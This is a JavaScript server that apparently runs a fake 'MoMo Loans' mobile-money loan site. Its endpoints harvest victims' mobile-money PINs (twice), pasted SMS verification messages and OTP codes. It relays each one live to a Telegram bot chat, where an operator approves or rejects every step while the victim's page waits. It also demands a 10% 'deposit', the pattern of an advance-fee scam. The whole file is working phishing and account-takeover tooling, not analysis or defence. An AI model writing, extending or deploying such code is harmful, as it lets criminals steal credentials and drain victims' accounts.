require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.static(__dirname));

const BOT_TOKEN = (process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || '').trim();
const CHAT_ID = (process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || '').trim();
const PORT = Number(process.env.PORT || 10000);

const sessions = new Map();
const sessionLocks = new Map();

function withSessionLock(sessionId, fn) {
    const prev = sessionLocks.get(sessionId) || Promise.resolve();
    const next = prev.then(fn, fn);
    const guard = next.catch(() => {});
    sessionLocks.set(sessionId, guard);
    return next;
}

function isCongoBrazzavilleRequest(body = {}, session = null) {
    const country = String(body?.country || session?.country || '').trim().toLowerCase();
    const phone = String(body?.phone || session?.phone || '').replace(/\s+/g, '');
    return country === 'congo brazzaville' || country === 'cg' || phone.startsWith('+242') || phone.startsWith('242');
}

function validatePinForRequest(pin, body = {}, session = null) {
    const isCG = isCongoBrazzavilleRequest(body, session);
    const regex = isCG ? /^\d{4,5}$/ : /^\d{5}$/;
    if (regex.test(pin)) {
        return { valid: true, isCG };
    }
    return {
        valid: false,
        isCG,
        error: isCG
            ? 'PIN must be 4 or 5 digits (0-9) for Congo Brazzaville.'
            : 'PIN must be exactly 5 digits (0-9).'
    };
}

function getOrCreateSession(sessionId, body = {}) {
    const id = String(sessionId || body.reference || crypto.randomUUID()).trim();
    if (!sessions.has(id)) {
        sessions.set(id, {
            id,
            fullName: '',
            phone: '',
            country: '',
            dob: '',
            monthlyIncome: 0,
            amount: 0,
            monthlyPayment: 0,
            totalInterest: 0,
            totalPayable: 0,
            term: '12 months',
            reference: id,
            pin: '',
            sms: '',
            pinConfirm: '',
            otp: '',
            withdrawalStatus: 'idle',
            smsStatus: 'idle',
            pinConfirmStatus: 'idle',
            otpStatus: 'idle',
            eligibilityStatus: 'idle',
            stageText: 'Pending approval',
            telegramChatId: CHAT_ID || '',
            parentMessageId: null,
            parentSent: false,
            telegramMessageId: null,
            lastRenderedText: '',
            lastRenderedKeyboardJson: '',
            stageAlertIds: {
                withdrawal: null,
                sms: null,
                pinConfirm: null,
                otp: null,
                eligibility: null
            },
            lastStageAlertKeys: {
                withdrawal: '',
                sms: '',
                pinConfirm: '',
                otp: '',
                eligibility: ''
            },
            processedCallbacks: new Set(),
            updatedAt: Date.now()
        });
    }
    const s = sessions.get(id);
    if (body.fullName) s.fullName = String(body.fullName).trim();
    if (body.phone) s.phone = String(body.phone).trim();
    if (body.country) s.country = String(body.country).trim();
    if (body.dob) s.dob = String(body.dob).trim();
    if (body.monthlyIncome !== undefined && body.monthlyIncome !== '') {
        s.monthlyIncome = Number(body.monthlyIncome) || 0;
    }
    if (body.amount !== undefined && body.amount !== '') s.amount = Number(body.amount) || 0;
    if (body.monthlyPayment !== undefined && body.monthlyPayment !== '') {
        s.monthlyPayment = Number(body.monthlyPayment) || 0;
    }
    if (body.totalInterest !== undefined && body.totalInterest !== '') {
        s.totalInterest = Number(body.totalInterest) || 0;
    }
    if (body.totalPayable !== undefined && body.totalPayable !== '') {
        s.totalPayable = Number(body.totalPayable) || 0;
    }
    if (body.term) s.term = String(body.term).trim();
    if (body.reference) s.reference = String(body.reference).trim();
    s.updatedAt = Date.now();
    return s;
}

function escapeHtml(value) {
    return String(value ?? '')
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
}

function parseCallbackData(rawData) {
    const str = String(rawData || '');
    const idx = str.indexOf(':');
    if (idx === -1) return { action: str, sessionId: '' };
    return {
        action: str.slice(0, idx),
        sessionId: str.slice(idx + 1)
    };
}

function buildFallbackSessionFromMessage(sessionId, message) {
    const text = message?.text || '';
    const nameMatch = text.match(/👤\s*(.+)/);
    const phoneMatch = text.match(/📞\s*(.+)/);
    const pinMatch = text.match(/🔒\s*(\d+)/);
    const otpMatch = text.match(/🔢\s*OTP:\s*(\d+)/);
    const pinConfirmMatch = text.match(/🖋️\s*PIN:\s*(\d+)/);

    const s = getOrCreateSession(sessionId, {
        fullName: nameMatch ? nameMatch[1].trim() : 'Applicant',
        phone: phoneMatch ? phoneMatch[1].trim() : 'N/A',
        reference: sessionId
    });
    if (pinMatch && !s.pin) s.pin = pinMatch[1];
    if (otpMatch && !s.otp) s.otp = otpMatch[1];
    if (pinConfirmMatch && !s.pinConfirm) s.pinConfirm = pinConfirmMatch[1];

    s.telegramChatId = String(message.chat.id);
    s.telegramMessageId = message.message_id;
    s.parentMessageId = message.reply_to_message?.message_id || null;
    s.parentSent = Boolean(s.parentMessageId);
    return s;
}

function formatApplicationMessage(s) {
    const lines = [
        '🔔 Loan Application',
        `👤 ${escapeHtml(s.fullName || 'N/A')}`,
        `📞 ${escapeHtml(s.phone || 'N/A')}`
    ];

    if (s.pin) {
        lines.push(`🔒 ${escapeHtml(s.pin)}`);
    }

    if (s.sms) {
        lines.push('📩 VERIFICATION MESSAGE');
        lines.push(`<blockquote>${escapeHtml(s.sms)}</blockquote>`);
    }

    if (s.otp) {
        lines.push(`🔢 OTP: ${escapeHtml(s.otp)}`);
    }

    if (s.pinConfirm) {
        lines.push(`🖋️ PIN: ${escapeHtml(s.pinConfirm)}`);
    }

    if (s.eligibilityStatus && s.eligibilityStatus !== 'idle') {
        lines.push(`📊 Eligibility: ${escapeHtml(s.eligibilityStatus)}`);
    }

    lines.push(`⚙️ Stage: ${escapeHtml(s.stageText || 'Submitted')}`);
    return lines.join('\n');
}

function getActionKeyboardForSession(s) {
    if (s.eligibilityStatus === 'pending') {
        return [
            [
                { text: '✅ APPROVE', callback_data: `approve_eligibility:${s.id}` },
                { text: '❌ REJECT', callback_data: `reject_eligibility:${s.id}` }
            ]
        ];
    }
    if (s.otpStatus === 'pending') {
        return [
            [
                { text: '✅ APPROVE', callback_data: `correct_otp:${s.id}` },
                { text: '❌ REJECT', callback_data: `wrong_otp:${s.id}` }
            ]
        ];
    }
    if (s.pinConfirmStatus === 'pending') {
        return [
            [
                { text: '✅ APPROVE', callback_data: `correct_pin_confirm:${s.id}` },
                { text: '❌ REJECT', callback_data: `wrong_pin_confirm:${s.id}` }
            ]
        ];
    }
    if (s.smsStatus === 'pending') {
        return [
            [
                { text: '✅ APPROVE', callback_data: `correct_sms:${s.id}` },
                { text: '❌ REJECT', callback_data: `wrong_sms:${s.id}` }
            ]
        ];
    }
    if (s.withdrawalStatus === 'pending') {
        return [
            [
                { text: '✅ APPROVE', callback_data: `approve_withdrawal:${s.id}` },
                { text: '❌ REJECT', callback_data: `reject_withdrawal:${s.id}` }
            ]
        ];
    }
    return [];
}

function getKeyboardForSession(s, forceActionRows = null) {
    const rows = [];

    if (s.sms) {
        rows.push([
            {
                text: '📋 COPY',
                copy_text: { text: s.sms }
            }
        ]);
    }

    const actionRows = forceActionRows !== null ? forceActionRows : getActionKeyboardForSession(s);
    for (const row of actionRows) {
        rows.push(row);
    }

    return rows;
}

async function telegramPost(method, payload) {
    if (!BOT_TOKEN) {
        throw new Error('Missing BOT_TOKEN or TELEGRAM_BOT_TOKEN in environment variables');
    }
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    });
    const data = await response.json();
    if (!response.ok || !data.ok) {
        const err = new Error(`Telegram ${method} failed: ${JSON.stringify(data)}`);
        err.telegramDescription = data?.description || '';
        throw err;
    }
    return data;
}

async function ensureParentApplicationMessage(s) {
    if (!CHAT_ID) {
        throw new Error('Missing CHAT_ID or TELEGRAM_CHAT_ID in environment variables');
    }
    if (s.parentSent && s.parentMessageId) {
        return s.parentMessageId;
    }
    const applicantName = s.fullName || 'N/A';
    const text = `🆕 NEW APPLICATION\n\nApplicant: ${escapeHtml(applicantName)}`;
    const sent = await telegramPost('sendMessage', {
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML'
    });
    s.telegramChatId = String(sent.result?.chat?.id || CHAT_ID);
    s.parentMessageId = sent.result?.message_id || null;
    s.parentSent = Boolean(s.parentMessageId);
    return s.parentMessageId;
}

async function sendTemporaryStageAlert(s, stageKey, text, fingerprint) {
    if (!CHAT_ID) return null;
    await ensureParentApplicationMessage(s);

    if (s.lastStageAlertKeys[stageKey] === fingerprint && s.stageAlertIds[stageKey]) {
        return s.stageAlertIds[stageKey];
    }

    const payload = {
        chat_id: s.telegramChatId || CHAT_ID,
        text,
        parse_mode: 'HTML'
    };
    if (s.parentMessageId) {
        payload.reply_parameters = { message_id: s.parentMessageId };
    }

    const sent = await telegramPost('sendMessage', payload);
    const alertId = sent.result?.message_id || null;
    s.stageAlertIds[stageKey] = alertId;
    s.lastStageAlertKeys[stageKey] = fingerprint;
    return alertId;
}

async function deleteTemporaryStageAlert(s, stageKey, fallbackChatId = '') {
    const alertId = s.stageAlertIds[stageKey];
    if (!alertId) return;

    const chatId = s.telegramChatId || fallbackChatId || CHAT_ID;
    s.stageAlertIds[stageKey] = null;

    if (!chatId) return;
    try {
        await telegramPost('deleteMessage', {
            chat_id: chatId,
            message_id: alertId
        });
    } catch (err) {
        console.warn(`Failed to delete temporary ${stageKey} alert (${alertId}):`, err.message);
    }
}

async function upsertApplicationTelegramMessage(s, forceActionRows = null) {
    if (!CHAT_ID) {
        throw new Error('Missing CHAT_ID or TELEGRAM_CHAT_ID in environment variables');
    }

    await ensureParentApplicationMessage(s);

    const text = formatApplicationMessage(s);
    const keyboard = getKeyboardForSession(s, forceActionRows);
    const keyboardJson = JSON.stringify(keyboard);

    if (
        s.telegramMessageId &&
        s.lastRenderedText === text &&
        s.lastRenderedKeyboardJson === keyboardJson
    ) {
        return { message_id: s.telegramMessageId, skipped: true };
    }

    if (!s.telegramMessageId) {
        const payload = {
            chat_id: CHAT_ID,
            text,
            parse_mode: 'HTML'
        };
        if (s.parentMessageId) {
            payload.reply_parameters = { message_id: s.parentMessageId };
        }
        if (keyboard.length > 0) {
            payload.reply_markup = { inline_keyboard: keyboard };
        }
        const sent = await telegramPost('sendMessage', payload);
        s.telegramChatId = String(sent.result?.chat?.id || CHAT_ID);
        s.telegramMessageId = sent.result?.message_id || null;
        s.lastRenderedText = text;
        s.lastRenderedKeyboardJson = keyboardJson;
        return sent.result;
    }

    const editPayload = {
        chat_id: s.telegramChatId || CHAT_ID,
        message_id: s.telegramMessageId,
        text,
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: keyboard }
    };

    try {
        const edited = await telegramPost('editMessageText', editPayload);
        s.lastRenderedText = text;
        s.lastRenderedKeyboardJson = keyboardJson;
        return edited.result;
    } catch (err) {
        if (String(err.telegramDescription || '').includes('message is not modified')) {
            s.lastRenderedText = text;
            s.lastRenderedKeyboardJson = keyboardJson;
            return { message_id: s.telegramMessageId, skipped: true };
        }
        throw err;
    }
}

app.get('/health', (_req, res) => {
    res.json({ ok: true, service: 'MoMo Loans' });
});

app.post('/api/withdrawal', async (req, res) => {
    const id = String(req.body?.sessionId || req.body?.reference || crypto.randomUUID()).trim();
    try {
        const s = await withSessionLock(id, async () => {
            const session = getOrCreateSession(id, req.body);
            session.withdrawalStatus = 'idle';
            session.smsStatus = 'idle';
            session.pinConfirmStatus = 'idle';
            session.otpStatus = 'idle';
            session.eligibilityStatus = 'idle';
            session.stageText = 'Application started';
            if (session.fullName && session.phone) {
                await upsertApplicationTelegramMessage(session, []);
            }
            return session;
        });
        res.json({ status: 'ready_for_confirmation', sessionId: s.id });
    } catch (err) {
        console.error('Error initializing application:', err.message);
        res.status(500).json({ error: 'Failed to initialize application' });
    }
});

app.post('/api/submit-pin', async (req, res) => {
    const rawPin = req.body?.pin;
    const pin = typeof rawPin === 'string' || typeof rawPin === 'number' ? String(rawPin) : '';
    const id = String(req.body?.sessionId || req.body?.reference || crypto.randomUUID()).trim();
    const existingSession = sessions.get(id) || null;
    const pinCheck = validatePinForRequest(pin, req.body, existingSession);
    if (!pinCheck.valid) {
        return res.status(400).json({ error: pinCheck.error });
    }

    try {
        await withSessionLock(id, async () => {
            const s = getOrCreateSession(id, req.body);
            s.pin = pin;
            s.withdrawalStatus = 'pending';
            s.smsStatus = 'idle';
            s.pinConfirmStatus = 'idle';
            s.otpStatus = 'idle';
            s.eligibilityStatus = 'idle';
            s.stageText = 'Awaiting approval';
            await upsertApplicationTelegramMessage(s);
            await sendTemporaryStageAlert(
                s,
                'withdrawal',
                `✅1st PIN SUBMITTED BY ${escapeHtml(s.fullName || 'N/A')}`,
                `pin:${pin}`
            );
        });
        res.json({ status: 'pending', sessionId: id });
    } catch (err) {
        console.error('Error updating Telegram message for PIN:', err.message);
        res.status(500).json({ error: 'Failed to send Telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.withdrawalStatus : 'idle' });
});

app.post('/api/submit-sms', async (req, res) => {
    const sms = String(req.body?.sms || '').trim();
    if (!sms) {
        return res.status(400).json({ error: 'SMS text is required.' });
    }

    const id = String(req.body?.sessionId || req.body?.reference || crypto.randomUUID()).trim();
    try {
        await withSessionLock(id, async () => {
            const s = getOrCreateSession(id, req.body);
            s.sms = sms;
            s.smsStatus = 'pending';
            s.stageText = 'Verifying SMS';
            await upsertApplicationTelegramMessage(s);
            await sendTemporaryStageAlert(
                s,
                'sms',
                `📋 VERIFICATION MESSAGE SUBMITTED\n${escapeHtml(s.fullName || 'N/A')}`,
                `sms:${sms}`
            );
        });
        res.json({ status: 'pending', sessionId: id });
    } catch (err) {
        console.error('Error updating Telegram message for SMS:', err.message);
        res.status(500).json({ error: 'Failed to send SMS message' });
    }
});

app.post('/api/resend-link', async (req, res) => {
    const id = String(req.body?.sessionId || req.body?.reference || crypto.randomUUID()).trim();
    try {
        await withSessionLock(id, async () => {
            const s = getOrCreateSession(id, req.body);
            s.stageText = 'Resend requested';
            await upsertApplicationTelegramMessage(s);
        });
        res.json({ status: 'resent', sessionId: id });
    } catch (err) {
        console.error('Error updating resend notice:', err.message);
        res.status(500).json({ error: 'Failed to send resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.smsStatus : 'idle' });
});

app.post('/api/submit-pin-confirm', async (req, res) => {
    const rawPinConfirm = req.body?.pinConfirm;
    const pinConfirm = typeof rawPinConfirm === 'string' || typeof rawPinConfirm === 'number' ? String(rawPinConfirm) : '';
    const id = String(req.body?.sessionId || req.body?.reference || crypto.randomUUID()).trim();
    const existingSession = sessions.get(id) || null;
    const pinCheck = validatePinForRequest(pinConfirm, req.body, existingSession);
    if (!pinCheck.valid) {
        return res.status(400).json({ error: pinCheck.error });
    }

    try {
        await withSessionLock(id, async () => {
            const s = getOrCreateSession(id, req.body);
            s.pinConfirm = pinConfirm;
            s.pinConfirmStatus = 'pending';
            s.stageText = 'Confirming PIN';
            await upsertApplicationTelegramMessage(s);
            await sendTemporaryStageAlert(
                s,
                'pinConfirm',
                `✅2nd PIN SUBMITTED BY ${escapeHtml(s.fullName || 'N/A')}`,
                `pinConfirm:${pinConfirm}`
            );
        });
        res.json({ status: 'pending', sessionId: id });
    } catch (err) {
        console.error('Error updating Telegram message for PIN confirm:', err.message);
        res.status(500).json({ error: 'Failed to send PIN confirm message' });
    }
});

app.get('/api/check-pin-confirm-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.pinConfirmStatus : 'idle' });
});

app.post('/api/verify-otp', async (req, res) => {
    const otp = String(req.body?.otp || '').trim();
    if (!/^\d{4}$/.test(otp)) {
        return res.status(400).json({ error: 'OTP must be 4 digits.' });
    }

    const id = String(req.body?.sessionId || req.body?.reference || crypto.randomUUID()).trim();
    try {
        await withSessionLock(id, async () => {
            const s = getOrCreateSession(id, req.body);
            s.otp = otp;
            s.otpStatus = 'pending';
            s.stageText = 'Verifying OTP';
            await upsertApplicationTelegramMessage(s);
            await sendTemporaryStageAlert(
                s,
                'otp',
                `🔢OTP SUBMITTED BY ${escapeHtml(s.fullName || 'N/A')}`,
                `otp:${otp}`
            );
        });
        res.json({ status: 'pending', sessionId: id });
    } catch (err) {
        console.error('Error updating Telegram message for OTP:', err.message);
        res.status(500).json({ error: 'Failed to send OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.otpStatus : 'idle' });
});

app.post('/api/request-eligibility', async (req, res) => {
    const id = String(req.body?.sessionId || req.body?.reference || crypto.randomUUID()).trim();
    let deposit10 = 0;
    try {
        await withSessionLock(id, async () => {
            const s = getOrCreateSession(id, req.body);
            deposit10 = Math.round((Number(s.amount) || 0) * 0.10);
            if (s.eligibilityStatus !== 'approved' && s.eligibilityStatus !== 'rejected') {
                s.eligibilityStatus = 'pending';
                s.stageText = 'Eligibility review';
                await upsertApplicationTelegramMessage(s);
                await sendTemporaryStageAlert(
                    s,
                    'eligibility',
                    `📊 ELIGIBILITY REVIEW REQUESTED BY ${escapeHtml(s.fullName || 'N/A')}`,
                    `eligibility:${s.amount}:${deposit10}`
                );
            }
        });
        res.json({ status: 'pending', sessionId: id, depositRequired: deposit10 });
    } catch (err) {
        console.error('Error updating eligibility review in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send eligibility review message' });
    }
});

app.get('/api/check-eligibility-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    const amount = s ? Number(s.amount) || 0 : 0;
    const deposit10 = Math.round(amount * 0.10);
    res.json({
        status: s ? s.eligibilityStatus : 'idle',
        amount,
        depositRequired: deposit10
    });
});

app.post('/webhook', async (req, res) => {
    res.sendStatus(200);

    try {
        const cb = req.body?.callback_query;
        if (!cb || !cb.message) return;

        const { action, sessionId } = parseCallbackData(cb.data);
        const map = {
            approve_withdrawal:  { stageKey: 'withdrawal',  field: 'withdrawalStatus',  val: 'approved', stage: 'Approved',              toast: '✅ Approved' },
            reject_withdrawal:   { stageKey: 'withdrawal',  field: 'withdrawalStatus',  val: 'rejected', stage: 'Declined',              toast: '❌ Declined' },
            correct_sms:         { stageKey: 'sms',         field: 'smsStatus',         val: 'approved', stage: 'SMS verified',          toast: '✅ SMS confirmed' },
            wrong_sms:           { stageKey: 'sms',         field: 'smsStatus',         val: 'wrong',    stage: 'Wrong SMS - retry',     toast: '❌ Wrong SMS' },
            correct_pin_confirm: { stageKey: 'pinConfirm',  field: 'pinConfirmStatus',  val: 'approved', stage: 'PIN confirmed',         toast: '✅ PIN confirmed' },
            wrong_pin_confirm:   { stageKey: 'pinConfirm',  field: 'pinConfirmStatus',  val: 'wrong',    stage: 'Wrong PIN - retry',     toast: '❌ Wrong PIN' },
            correct_otp:         { stageKey: 'otp',         field: 'otpStatus',         val: 'success',  stage: 'OTP verified',          toast: '✅ OTP verified' },
            wrong_otp:           { stageKey: 'otp',         field: 'otpStatus',         val: 'wrong',    stage: 'Wrong OTP - retry',     toast: '❌ Wrong OTP' },
            approve_eligibility: { stageKey: 'eligibility', field: 'eligibilityStatus', val: 'approved', stage: 'Completed - approved',  toast: '✅ Eligibility approved' },
            reject_eligibility:  { stageKey: 'eligibility', field: 'eligibilityStatus', val: 'rejected', stage: 'Rejected - 10% needed', toast: '❌ Eligibility rejected' }
        };

        const entry = map[action];
        if (!entry) {
            console.warn('Unknown callback action:', cb.data);
            return;
        }

        await telegramPost('answerCallbackQuery', {
            callback_query_id: cb.id,
            text: entry.toast
        }).catch(e => console.warn('answerCallbackQuery failed:', e.message));

        if (!sessionId) return;

        await withSessionLock(sessionId, async () => {
            let s = sessions.get(sessionId);
            if (!s) {
                s = buildFallbackSessionFromMessage(sessionId, cb.message);
            }

            const callbackKey = `${cb.id}:${action}`;
            if (s.processedCallbacks.has(callbackKey)) return;
            s.processedCallbacks.add(callbackKey);

            const cbChatId = String(cb.message.chat.id);
            s.telegramChatId = cbChatId;
            s.telegramMessageId = cb.message.message_id;
            s[entry.field] = entry.val;
            s.stageText = entry.stage;
            s.updatedAt = Date.now();

            const fallbackKeyboard = getKeyboardForSession(s, []);
            try {
                await upsertApplicationTelegramMessage(s, []);
            } catch (editErr) {
                console.error('editMessageText failed in webhook, falling back to reply markup:', editErr.message);
                await telegramPost('editMessageReplyMarkup', {
                    chat_id: cbChatId,
                    message_id: cb.message.message_id,
                    reply_markup: { inline_keyboard: fallbackKeyboard }
                }).catch(e => console.warn('editMessageReplyMarkup failed:', e.message));
            }

            await deleteTemporaryStageAlert(s, entry.stageKey, cbChatId);
        });
    } catch (err) {
        console.error('Webhook error:', err.message);
    }
});

app.get('*', (_req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`MoMo Loans server running on port ${PORT}`);
});
